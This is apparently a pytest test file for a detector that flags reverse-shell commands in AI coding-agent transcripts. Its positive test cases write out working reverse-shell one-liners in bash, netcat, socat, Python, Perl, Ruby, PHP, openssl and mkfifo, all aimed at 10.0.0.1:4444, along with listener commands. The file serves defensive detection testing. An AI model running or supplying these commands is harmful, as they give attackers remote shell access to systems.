from __future__ import annotations

import json
from pathlib import Path

import pytest

from agent_soc.engine import analyze
from agent_soc.models import Severity
from agent_soc.policy import Policy



def _findings_for(path: Path, policy: Policy | None = None):
    sessions, findings, warnings = analyze([path], policy or Policy())
    return sessions, findings, warnings


def _by_rule(findings, rule: str):
    return [f for f in findings if f.rule == rule]


#
# Positive cases — commands that should trigger REVERSE_SHELL
# These use the make_transcript fixture pattern from conftest.py
#


POSITIVE_CASES: list[tuple[str, str]] = [
    # bash -i >& /dev/tcp/host/port
    ('bash -i >& /dev/tcp/10.0.0.1/4444', 'bash_reverse_shell'),
    # bash -i >& /dev/udp/host/port
    ('bash -i >& /dev/udp/10.0.0.1/4444', 'bash_reverse_shell'),
    # nc -e /bin/sh
    ('nc -e /bin/sh 10.0.0.1 4444', 'nc_reverse_shell'),
    # nc -c /bin/sh
    ('nc -c /bin/sh 10.0.0.1 4444', 'nc_reverse_shell'),
    # ncat --exec /bin/sh
    ('ncat --exec /bin/sh 10.0.0.1 4444', 'nc_reverse_shell'),
    # ncat -c /bin/sh
    ('ncat -c /bin/sh 10.0.0.1 4444', 'nc_reverse_shell'),
    # socat exec:sh|bash
    ('socat exec:sh|bash', 'socat_reverse_shell'),
    # socat TCP:host:port EXEC:/bin/sh
    ('socat TCP:host:4444 EXEC:/bin/sh', 'socat_reverse_shell'),
    # socat TCP4 with pty options and quoted shell
    ('socat TCP4:10.0.0.1:4444 EXEC:"/bin/bash -li",pty,stderr,setsid,sigint,sane', 'socat_reverse_shell'),
    # Python socket+subprocess+os reverse shell one-liner
    (
        'python -c \'import socket,subprocess,os;s=socket.socket();s.connect(("10.0.0.1",4444));os.dup2(s,0);os.dup2(s,1);os.dup2(s,2);p=subprocess.call(["/bin/bash","-i"])\'',
        'python_reverse_shell',
    ),
    # Python3 socket + os.dup2 + pty.spawn("sh")
    (
        'python3 -c \'import socket,os,pty;s=socket.socket();s.connect(("10.0.0.1",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("sh")\'',
        'python_reverse_shell',
    ),
    # Perl reverse shell
    ('perl -e \'use Socket;exec("/bin/sh")\'', 'perl_reverse_shell'),
    # Ruby reverse shell
    ('ruby -rsocket -e \'f=TCPSocket.open("10.0.0.1",4444");exec("/bin/sh")\'', 'ruby_reverse_shell'),
    # PHP reverse shell
    ('php -r \'$sock=fsockopen("10.0.0.1",4444");exec("/bin/sh")\'', 'php_reverse_shell'),
    # openssl s_client piped to sh
    ('openssl s_client -quiet -connect 10.0.0.1:4444 | sh', 'openssl_reverse_shell'),
    # mkfifo reverse shell
    ('mkfifo /tmp/f; nc -e /bin/sh 10.0.0.1 4444 < /tmp/f | /bin/sh > /tmp/f', 'mkfifo_reverse_shell'),
    # Listener: nc -l
    ('nc -l -p 4444', 'listener'),
    # Listener: ncat -l
    ('ncat -l -p 4444', 'listener'),
    # Listener: socat TCP-LISTEN:4444 EXEC:/bin/sh
    ('socat TCP-LISTEN:4444 EXEC:/bin/sh', 'listener'),
]


#
# Negative cases — commands that should NOT trigger REVERSE_SHELL
#


NEGATIVE_CASES: list[str] = [
    # ordinary nc host port without -e/--exec/shell
    'nc 10.0.0.1 4444',
    # normal ssh
    'ssh user@server.example uptime',
    # python http.server
    'python -m http.server 8080',
    # openssl s_client without pipe to shell
    'openssl s_client -connect 10.0.0.1:4444',
    # ordinary curl
    'curl -s https://example.com',
    # nc with -u (UDP) but no exec
    'nc -u 10.0.0.1 4444',
    # chmod
    'chmod 777 script.sh',
    # rm
    'rm -rf /tmp/test',
    # git push
    'git push origin main',
    # sudo apt-get update
    'sudo apt-get update',
    # wget without pipe to shell
    'wget -q https://example.com/x.sh',
    # python socket server (dev use) - no reverse shell pattern
    'python -c \'import socket; s=socket.socket(); s.bind(("0.0.0.0",8080)); s.listen(1)\'',
    # normal Python log redirection to a local file (no socket)
    "python3 -c 'import os; log=open(\"/tmp/app.log\",\"a\"); os.dup2(log.fileno(),1); os.dup2(log.fileno(),2)'",
    # python daemon-style stdio redirection to /dev/null (no socket)
    "python -c 'import os; fd=os.open(\"/dev/null\", os.O_RDWR); os.dup2(fd,0); os.dup2(fd,1); os.dup2(fd,2)'",
    # text mentioning python/socket/dup2 is not a reverse shell command
    "echo 'python socket os.dup2 example'",
    # echo command
    'echo hello world',
    # ifconfig
    'ifconfig',
    # netstat
    'netstat -an',
    # screen command
    'screen -R',
    # tmux command
    'tmux new -s session',
]


def _make_transcript(command: str) -> Path:
    """Create a minimal synthetic transcript for a single Bash command.

    Returns the path to the created transcript file.
    Based on the pattern from tests/conftest.py:_write_transcript.
    """
    import sys
    from pathlib import Path

    SRC = Path(__file__).resolve().parent.parent / "src"
    if str(SRC) not in sys.path:
        sys.path.insert(0, str(SRC))

    FIXTURES = Path(__file__).resolve().parent / "fixtures"

    counter_dict = {"n": 0}

    def _make():
        counter_dict["n"] += 1
        cwd_path = Path("/tmp/ws")
        cwd_path.mkdir(parents=True, exist_ok=True)
        fname = FIXTURES / f"transcript_{counter_dict['n']}.jsonl"
        lines: list[str] = []
        lines.append(
            json.dumps(
                {
                    "type": "user",
                    "sessionId": "sess-test-0001",
                    "cwd": "/tmp/ws",
                    "timestamp": "2026-01-01T00:00:00.000Z",
                    "uuid": "u-0000",
                    "message": {"role": "user", "content": "synthetic prompt"},
                }
            )
        )
        calls = [{"tool": "Bash", "input": {"command": command}}]
        for i, call in enumerate(calls, start=1):
            tid = f"tu-{i:03d}"
            lines.append(
                json.dumps(
                    {
                        "type": "assistant",
                        "sessionId": "sess-test-0001",
                        "cwd": "/tmp/ws",
                        "timestamp": f"2026-01-01T00:00:{i:02d}.000Z",
                        "uuid": f"a-{i:04d}",
                        "message": {
                            "role": "assistant",
                            "content": [
                                {
                                    "type": "tool_use",
                                    "id": tid,
                                    "name": call["tool"],
                                    "input": call.get("input", {}),
                                }
                            ],
                        },
                    }
                )
            )
            if "result" in call and call["result"] is not None:
                lines.append(
                    json.dumps(
                        {
                            "type": "user",
                            "sessionId": "sess-test-0001",
                            "cwd": "/tmp/ws",
                            "timestamp": f"2026-01-01T00:01:{i:02d}.000Z",
                            "uuid": f"r-{i:04d}",
                            "message": {
                                "type": "tool_result",
                                "tool_use_id": tid,
                                "content": call["result"],
                                "is_error": bool(call.get("is_error", False)),
                            },
                        }
                    )
                )
        fname.write_text("\n".join(lines) + "\n", encoding="utf-8")
        return fname

    return _make()


#
# Policy disable/override tests
#


def test_reverse_shell_policy_disable(make_transcript, tmp_path: Path) -> None:
    """Reverse shell rule should be disabled when policy disables it."""
    path = _make_transcript("bash -i >& /dev/tcp/10.0.0.1/4444")
    policy = Policy(disable_rules={"REVERSE_SHELL"})
    _, findings, _ = _findings_for(path, policy)
    assert not _by_rule(findings, "REVERSE_SHELL")


def test_reverse_shell_policy_override_raises_severity(make_transcript, tmp_path: Path) -> None:
    """Reverse shell severity can be overridden via policy."""
    path = _make_transcript("bash -i >& /dev/tcp/10.0.0.1/4444")
    policy = Policy(severity_overrides={"REVERSE_SHELL": Severity.HIGH})
    _, findings, _ = _findings_for(path, policy)
    matches = _by_rule(findings, "REVERSE_SHELL")
    assert matches and matches[0].severity == Severity.HIGH


#
# Positive case tests
#


@pytest.mark.parametrize("command, expected_match", POSITIVE_CASES)
def test_reverse_shell_positives(make_transcript, command: str, expected_match: str) -> None:
    """Positive reverse shell patterns should be detected."""
    path = _make_transcript(command)
    _, findings, _ = _findings_for(path)
    matches = _by_rule(findings, "REVERSE_SHELL")
    assert matches, (
        f"command did not trigger REVERSE_SHELL: {command!r}; "
        f"got rules {[(f.rule, f.evidence.matched) for f in findings]}"
    )
    assert matches[0].evidence.matched == expected_match, (
        f"expected matched='{expected_match}', got '{matches[0].evidence.matched}'"
    )


#
# Negative case tests
#


@pytest.mark.parametrize("command", NEGATIVE_CASES)
def test_reverse_shell_negatives(make_transcript, command: str) -> None:
    """Benign commands should not trigger REVERSE_SHELL."""
    path = _make_transcript(command)
    _, findings, _ = _findings_for(path)
    matches = _by_rule(findings, "REVERSE_SHELL")
    assert not matches, (
        f"benign command triggered REVERSE_SHELL unexpectedly: {command!r}; "
        f"got rules {[(f.rule, f.evidence.matched) for f in findings]}"
    )


#
# Policy disable/override and metadata tests
#


def test_reverse_shell_metadata(make_transcript, tmp_path: Path) -> None:
    """REVERSE_SHELL rule has correct metadata."""
    path = _make_transcript("bash -i >& /dev/tcp/10.0.0.1/4444")
    _, findings, _ = _findings_for(path)
    matches = _by_rule(findings, "REVERSE_SHELL")
    assert matches, "REVERSE_SHELL should fire for bash reverse shell"
    from agent_soc.rules import RULE_INDEX
    assert "REVERSE_SHELL" in RULE_INDEX
    rule_meta = RULE_INDEX["REVERSE_SHELL"]
    assert rule_meta.id == "REVERSE_SHELL"
    assert rule_meta.category == "network-exfiltration"
    assert rule_meta.default_severity == Severity.CRITICAL
    assert len(rule_meta.description) > 0
    assert len(rule_meta.remediation) > 0
    assert len(rule_meta.limitations) > 0
    # Check finding details
    f = matches[0]
    assert f.rule == "REVERSE_SHELL"
    assert f.severity == Severity.CRITICAL
    assert f.category == "network-exfiltration"
    assert f.evidence.matched is not None
    # Host and port should be redacted in excerpt
    assert "10.0.0.1" not in f.evidence.excerpt
    assert "4444" not in f.evidence.excerpt


def test_reverse_shell_redacted_excerpt(make_transcript, tmp_path: Path) -> None:
    """Finding excerpt should redact host/port information."""
    path = _make_transcript("bash -i >& /dev/tcp/10.0.0.1/4444")
    _, findings, _ = _findings_for(path)
    matches = _by_rule(findings, "REVERSE_SHELL")
    assert matches
    f = matches[0]
    excerpt = f.evidence.excerpt
    assert "[redacted]" in excerpt or "10.0.0.1" not in excerpt
    assert "4444" not in excerpt


def test_clean_fixture_no_reverse_shell() -> None:
    """Clean fixture should not trigger REVERSE_SHELL."""
    from conftest import FIXTURES
    clean = FIXTURES / "claude_code_clean.jsonl"
    sessions, findings, _ = _findings_for(clean)
    assert not _by_rule(findings, "REVERSE_SHELL")
